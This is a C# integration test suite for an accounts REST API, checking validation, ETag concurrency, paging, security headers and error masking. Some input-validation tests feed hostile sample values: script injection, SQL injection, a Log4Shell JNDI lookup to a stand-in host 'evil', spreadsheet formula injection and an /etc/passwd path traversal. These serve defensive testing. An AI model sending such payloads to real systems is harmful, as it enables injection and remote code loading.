using System.Net;
using System.Net.Http.Json;
using System.Text;
using System.Text.Json;
using NSubstitute;
using NSubstitute.ExceptionExtensions;
using Pragma.Accounts.Domain.Model.Accounts;
using Pragma.Accounts.Domain.Model.Accounts.AccountAggregate;
using Pragma.Accounts.Domain.Model.Exceptions;
using Pragma.Accounts.Domain.Model.SharedKernel;
using Pragma.Accounts.Infrastructure.Api;

namespace Pragma.Accounts.Tests.Api;

public sealed class AccountsApiTests(AccountsApiFactory factory) : IClassFixture<AccountsApiFactory>
{
    private const string Base = AccountEndpoints.BasePath;
    private readonly HttpClient _client = factory.CreateOwnerClient();
    private readonly HttpClient _admin = factory.CreateAdminClient();
    private readonly CancellationToken _ct = TestContext.Current.CancellationToken;

    [Fact]
    public async Task Create_Valid_Returns201WithLocationETagAndMaskedEmail()
    {
        var response = await _client.PostAsJsonAsync(Base, NewAccount(), _ct);

        Assert.Equal(HttpStatusCode.Created, response.StatusCode);
        var body = await response.Content.ReadFromJsonAsync<AccountResponse>(_ct);
        Assert.NotNull(body);
        Assert.Equal($"{Base}/{body.Id}", response.Headers.Location!.ToString());
        Assert.Equal("\"1\"", response.Headers.ETag!.Tag);
        Assert.Equal("a***@example.com", body.Email);
        Assert.Equal("ACTIVE", body.Status);
        Assert.Contains(factory.Publisher.Events, e => e.AggregateId == body.Id && e.Type == AccountEventTypes.Created);
    }

    [Fact]
    public async Task Create_NeverReturnsTheRawEmail()
    {
        var response = await _client.PostAsJsonAsync(Base, NewAccount(), _ct);

        var raw = await response.Content.ReadAsStringAsync(_ct);

        Assert.DoesNotContain("ana.perez@example.com", raw, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Create_Invalid_Returns400ValidationProblemWithCode()
    {
        var response = await _client.PostAsJsonAsync(Base, new AccountRequest("", "not-an-email", "SAVINGS", -1m), _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        Assert.Equal("application/problem+json", response.Content.Headers.ContentType?.MediaType);
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.ValidationError.Code, problem.RootElement.GetProperty("code").GetString());
        var errors = problem.RootElement.GetProperty("errors");
        Assert.True(errors.TryGetProperty("holderName", out _));
        Assert.True(errors.TryGetProperty("email", out _));
        Assert.True(errors.TryGetProperty("balance", out _));
    }

    [Theory]
    [InlineData("<script>alert(1)</script>")]
    [InlineData("Robert'); DROP TABLE accounts;--")]
    [InlineData("Ana\u0000Perez")]
    [InlineData("${jndi:ldap://evil/a}")]
    [InlineData("=cmd|' /C calc'!A0")]
    public async Task Create_HolderNameOutsideTheAllowlist_Returns400(string holderName)
    {
        var response = await _client.PostAsJsonAsync(Base, NewAccount() with { HolderName = holderName }, _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.True(problem.RootElement.GetProperty("errors").TryGetProperty("holderName", out _));
    }

    [Theory]
    [InlineData("SAVINGS; DROP TABLE accounts")]
    [InlineData("<b>SAVINGS</b>")]
    [InlineData("../../etc/passwd")]
    public async Task Create_AccountTypeOutsideTheAllowlist_Returns400(string accountType)
    {
        var response = await _client.PostAsJsonAsync(Base, NewAccount() with { AccountType = accountType }, _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.True(problem.RootElement.GetProperty("errors").TryGetProperty("accountType", out _));
    }

    [Theory]
    [InlineData("Mar\u00eda Jos\u00e9 O'Neil-P\u00e9rez Jr.")]
    [InlineData("\u5f20\u4f1f")]
    public async Task Create_InternationalNames_AreAccepted(string holderName) =>
        Assert.Equal(HttpStatusCode.Created, (await _client.PostAsJsonAsync(Base, NewAccount() with { HolderName = holderName }, _ct)).StatusCode);

    [Fact]
    public async Task Create_TooManyDecimals_Returns400() =>
        Assert.Equal(HttpStatusCode.BadRequest,
            (await _client.PostAsJsonAsync(Base, NewAccount() with { Balance = 1.123456m }, _ct)).StatusCode);

    [Fact]
    public async Task Create_InvalidStatus_Returns400() =>
        Assert.Equal(HttpStatusCode.BadRequest, (await _client.PostAsJsonAsync(Base, NewAccount() with { Status = "CLOSED" }, _ct)).StatusCode);

    [Fact]
    public async Task Create_MalformedJson_Returns400Problem()
    {
        using var content = new StringContent("{ not json", Encoding.UTF8, "application/json");

        var response = await _client.PostAsync(Base, content, _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.ValidationError.Code, problem.RootElement.GetProperty("code").GetString());
    }

    [Fact]
    public async Task Get_Existing_Returns200WithETag()
    {
        var id = await CreateAsync();

        var response = await _client.GetAsync($"{Base}/{id}", _ct);

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        Assert.Equal("\"1\"", response.Headers.ETag!.Tag);
        Assert.Equal(id, (await response.Content.ReadFromJsonAsync<AccountResponse>(_ct))?.Id);
    }

    [Fact]
    public async Task Get_Missing_Returns404ProblemWithCodeAndCorrelationId()
    {
        using var request = new HttpRequestMessage(HttpMethod.Get, $"{Base}/does-not-exist");
        request.Headers.Add("X-Correlation-Id", "test-correlation-0001");

        var response = await _client.SendAsync(request, _ct);

        Assert.Equal(HttpStatusCode.NotFound, response.StatusCode);
        Assert.Equal("test-correlation-0001", response.Headers.GetValues("X-Correlation-Id").Single());
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.AccountNotFound.Code, problem.RootElement.GetProperty("code").GetString());
        Assert.Equal("test-correlation-0001", problem.RootElement.GetProperty("correlationId").GetString());
    }

    [Fact]
    public async Task InvalidCorrelationId_IsReplaced()
    {
        using var request = new HttpRequestMessage(HttpMethod.Get, $"{Base}?limit=1");
        request.Headers.Add("X-Correlation-Id", "bad id with spaces");

        var response = await _client.SendAsync(request, _ct);

        var returned = response.Headers.GetValues("X-Correlation-Id").Single();
        Assert.NotEqual("bad id with spaces", returned);
        Assert.True(Guid.TryParse(returned, out _));
    }

    [Fact]
    public async Task Responses_IncludeSecurityHeadersAndHsts()
    {
        var response = await _client.GetAsync($"{Base}?limit=1", _ct);

        Assert.Equal("max-age=31536000; includeSubDomains", response.Headers.GetValues("Strict-Transport-Security").Single());
        Assert.Equal("nosniff", response.Headers.GetValues("X-Content-Type-Options").Single());
        Assert.Equal("DENY", response.Headers.GetValues("X-Frame-Options").Single());
        Assert.Contains("default-src 'none'", response.Headers.GetValues("Content-Security-Policy").Single(), StringComparison.Ordinal);
        Assert.Equal("no-referrer", response.Headers.GetValues("Referrer-Policy").Single());
        Assert.False(response.Headers.Contains("Server"));
    }

    [Fact]
    public async Task SwaggerUi_IsServedWithItsOwnContentSecurityPolicy_WhenEnabled()
    {
        var response = await factory.CreateClient().GetAsync("/swagger/index.html", _ct);

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        Assert.Contains("default-src 'self'", response.Headers.GetValues("Content-Security-Policy").Single(), StringComparison.Ordinal);
    }

    [Fact]
    public async Task List_ReturnsOnlyTheCallersAccounts_InPages()
    {
        var owner = factory.CreateClientFor("list-owner-" + Guid.NewGuid().ToString("N"));
        for (var i = 0; i < 5; i++)
        {
            (await owner.PostAsJsonAsync(Base, NewAccount(), _ct)).EnsureSuccessStatusCode();
        }

        var first = (await owner.GetFromJsonAsync<PageResponse<AccountResponse>>($"{Base}?limit=2", _ct))!;
        var second = (await owner.GetFromJsonAsync<PageResponse<AccountResponse>>($"{Base}?limit=2&cursor={first.NextCursor}", _ct))!;
        var third = (await owner.GetFromJsonAsync<PageResponse<AccountResponse>>($"{Base}?limit=2&cursor={second.NextCursor}", _ct))!;

        Assert.Equal(2, first.Items.Count);
        Assert.Equal(2, second.Items.Count);
        Assert.Single(third.Items);
        Assert.Null(third.NextCursor);
        Assert.Empty(first.Items.Select(a => a.Id).Intersect(second.Items.Select(a => a.Id)));
        Assert.True(string.CompareOrdinal(first.Items[^1].Id, second.Items[0].Id) < 0);
    }

    [Fact]
    public async Task List_WithAnInvalidCursor_Returns400() =>
        Assert.Equal(HttpStatusCode.BadRequest, (await _client.GetAsync($"{Base}?cursor=***", _ct)).StatusCode);

    [Fact]
    public async Task Put_WithoutIfMatch_Returns428()
    {
        var id = await CreateAsync();

        var response = await _client.PutAsJsonAsync($"{Base}/{id}", NewAccount(), _ct);

        Assert.Equal((HttpStatusCode)428, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.PreconditionRequired.Code, problem.RootElement.GetProperty("code").GetString());
    }

    [Fact]
    public async Task Put_WithCurrentETag_ReplacesAndReturnsTheNewETag()
    {
        var id = await CreateAsync();

        var response = await SendWithIfMatch(HttpMethod.Put, $"{Base}/{id}", "\"1\"", NewAccount() with { HolderName = "Reemplazo" });

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        Assert.Equal("\"2\"", response.Headers.ETag!.Tag);
        Assert.Equal("Reemplazo", (await response.Content.ReadFromJsonAsync<AccountResponse>(_ct))!.HolderName);
    }

    [Theory]
    [InlineData("\"99\"")]
    [InlineData("garbage")]
    [InlineData("\"not-a-revision\"")]
    [InlineData("\"  \"")]
    public async Task Put_WithStaleOrUnparseableETag_Returns412(string ifMatch)
    {
        var id = await CreateAsync();

        var response = await SendWithIfMatch(HttpMethod.Put, $"{Base}/{id}", ifMatch, NewAccount());

        Assert.Equal(HttpStatusCode.PreconditionFailed, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.PreconditionFailed.Code, problem.RootElement.GetProperty("code").GetString());
    }

    [Fact]
    public async Task Put_AcceptsAWeakETag()
    {
        var id = await CreateAsync();

        var response = await SendWithIfMatch(HttpMethod.Put, $"{Base}/{id}", "W/\"1\"", NewAccount());

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
    }

    [Fact]
    public async Task Put_Invalid_Returns400() =>
        Assert.Equal(HttpStatusCode.BadRequest,
            (await _client.PutAsJsonAsync($"{Base}/x", new AccountRequest(null, null, null, null), _ct)).StatusCode);

    [Fact]
    public async Task TwoConcurrentUpdatesWithTheSameETag_OnlyOneWins()
    {
        var id = await CreateAsync();

        var first = await SendWithIfMatch(HttpMethod.Patch, $"{Base}/{id}", "\"1\"", new AccountPatchRequest("First", null, null, null, null));
        var second = await SendWithIfMatch(HttpMethod.Patch, $"{Base}/{id}", "\"1\"", new AccountPatchRequest("Second", null, null, null, null));

        Assert.Equal(HttpStatusCode.OK, first.StatusCode);
        Assert.Equal(HttpStatusCode.PreconditionFailed, second.StatusCode);
        Assert.Equal("First", (await _client.GetFromJsonAsync<AccountResponse>($"{Base}/{id}", _ct))!.HolderName);
    }

    [Fact]
    public async Task Patch_UpdatesOnlyGivenFields()
    {
        var id = await CreateAsync();

        var response = await SendWithIfMatch(HttpMethod.Patch, $"{Base}/{id}", "\"1\"", new AccountPatchRequest(null, null, null, 999m, null));

        var body = await response.Content.ReadFromJsonAsync<AccountResponse>(_ct);
        Assert.Equal(999m, body!.Balance);
        Assert.Equal("Ana Perez", body.HolderName);
    }

    [Fact]
    public async Task Patch_WithoutIfMatch_Returns428()
    {
        var id = await CreateAsync();

        var response = await _client.PatchAsJsonAsync($"{Base}/{id}", new AccountPatchRequest(null, null, null, 1m, null), _ct);

        Assert.Equal((HttpStatusCode)428, response.StatusCode);
    }

    [Fact]
    public async Task Patch_Invalid_Returns400()
    {
        var response = await _client.PatchAsJsonAsync($"{Base}/x",
            new AccountPatchRequest(new string('x', 200), "bad", new string('t', 40), -5m, "NOPE"), _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
    }

    [Fact]
    public async Task Delete_ByAdmin_Returns204_AndTheAccountDisappears()
    {
        var id = await CreateAsync();

        Assert.Equal(HttpStatusCode.NoContent, (await _admin.DeleteAsync($"{Base}/{id}", _ct)).StatusCode);

        Assert.Equal(HttpStatusCode.NotFound, (await _admin.GetAsync($"{Base}/{id}", _ct)).StatusCode);
        Assert.Contains(factory.Publisher.Events, e => e.AggregateId == id && e.Type == AccountEventTypes.Deleted);
    }

    [Fact]
    public async Task Delete_WithStaleIfMatch_Returns412()
    {
        var id = await CreateAsync();
        using var request = new HttpRequestMessage(HttpMethod.Delete, $"{Base}/{id}");
        request.Headers.TryAddWithoutValidation("If-Match", "\"7\"");

        var response = await _admin.SendAsync(request, _ct);

        Assert.Equal(HttpStatusCode.PreconditionFailed, response.StatusCode);
    }

    [Fact]
    public async Task Query_SearchesWithBody_ScopedToTheCaller()
    {
        var owner = factory.CreateClientFor("search-owner-" + Guid.NewGuid().ToString("N"));
        (await owner.PostAsJsonAsync(Base, NewAccount(), _ct)).EnsureSuccessStatusCode();
        await CreateAsync();
        using var request = new HttpRequestMessage(new HttpMethod("QUERY"), $"{Base}/search?limit=50")
        {
            Content = JsonContent.Create(new AccountSearchRequest(AccountStatusCodes.Active, null, null)),
        };

        var response = await owner.SendAsync(request, _ct);

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        var page = await response.Content.ReadFromJsonAsync<PageResponse<AccountResponse>>(_ct);
        Assert.Single(page!.Items);
    }

    [Fact]
    public async Task CreditScore_ReturnsScore()
    {
        var id = await CreateAsync();
        factory.CreditScores.GetAsync(id, Arg.Any<CancellationToken>()).Returns(new CreditScore(id, 680, "B"));

        var score = await _client.GetFromJsonAsync<CreditScoreResponse>($"{Base}/{id}/credit-score", _ct);

        Assert.Equal(680, score!.Score);
    }

    [Fact]
    public async Task CreditScore_ProviderDown_Returns503()
    {
        var id = await CreateAsync();
        factory.CreditScores.GetAsync(id, Arg.Any<CancellationToken>()).ThrowsAsync(new TechnicalException(ErrorCatalog.CreditScoreUnavailable));

        var response = await _client.GetAsync($"{Base}/{id}/credit-score", _ct);

        Assert.Equal(HttpStatusCode.ServiceUnavailable, response.StatusCode);
        using var problem = await ReadJson(response);
        Assert.Equal(ErrorCatalog.CreditScoreUnavailable.Code, problem.RootElement.GetProperty("code").GetString());
    }

    [Fact]
    public async Task DatabaseOutage_Returns503WithoutInternalDetails()
    {
        var id = await CreateAsync();
        factory.CreditScores.GetAsync(id, Arg.Any<CancellationToken>())
            .ThrowsAsync(new TechnicalException(ErrorCatalog.DatabaseUnavailable, innerException: new InvalidOperationException("connection string leaked")));

        var response = await _client.GetAsync($"{Base}/{id}/credit-score", _ct);

        Assert.Equal(HttpStatusCode.ServiceUnavailable, response.StatusCode);
        Assert.DoesNotContain("connection string leaked", await response.Content.ReadAsStringAsync(_ct), StringComparison.Ordinal);
    }

    [Fact]
    public async Task UnexpectedError_Returns500WithoutInternalDetails()
    {
        var id = await CreateAsync();
        factory.CreditScores.GetAsync(id, Arg.Any<CancellationToken>()).ThrowsAsync(new InvalidOperationException("secret internal detail"));

        var response = await _client.GetAsync($"{Base}/{id}/credit-score", _ct);

        Assert.Equal(HttpStatusCode.InternalServerError, response.StatusCode);
        var body = await response.Content.ReadAsStringAsync(_ct);
        Assert.DoesNotContain("secret internal detail", body, StringComparison.Ordinal);
        Assert.Contains(ErrorCatalog.UnexpectedError.Code, body, StringComparison.Ordinal);
    }

    [Fact]
    public async Task HealthLive_IsAnonymous() =>
        Assert.Equal(HttpStatusCode.OK, (await factory.CreateClient().GetAsync("/health/live", _ct)).StatusCode);

    [Fact]
    public async Task UnknownRoute_Returns404Problem_ForAnAuthenticatedCaller()
    {
        var response = await _client.GetAsync("/nope", _ct);

        Assert.Equal(HttpStatusCode.NotFound, response.StatusCode);
        Assert.Equal("application/problem+json", response.Content.Headers.ContentType?.MediaType);
    }

    [Fact]
    public async Task UnknownRoute_IsDeniedBeforeAnonymousCallersLearnAnything() =>
        Assert.Equal(HttpStatusCode.Unauthorized, (await factory.CreateClient().GetAsync("/nope", _ct)).StatusCode);

    private static AccountRequest NewAccount() => new("Ana Perez", "ana.perez@example.com", "SAVINGS", 100m);

    private async Task<string> CreateAsync()
    {
        var response = await _client.PostAsJsonAsync(Base, NewAccount(), _ct);
        response.EnsureSuccessStatusCode();
        return (await response.Content.ReadFromJsonAsync<AccountResponse>(_ct))!.Id;
    }

    private Task<HttpResponseMessage> SendWithIfMatch<T>(HttpMethod method, string url, string ifMatch, T body)
    {
        var request = new HttpRequestMessage(method, url) { Content = JsonContent.Create(body) };
        request.Headers.TryAddWithoutValidation("If-Match", ifMatch);
        return _client.SendAsync(request, _ct);
    }

    private async Task<JsonDocument> ReadJson(HttpResponseMessage response) =>
        await JsonDocument.ParseAsync(await response.Content.ReadAsStreamAsync(_ct), cancellationToken: _ct);
}
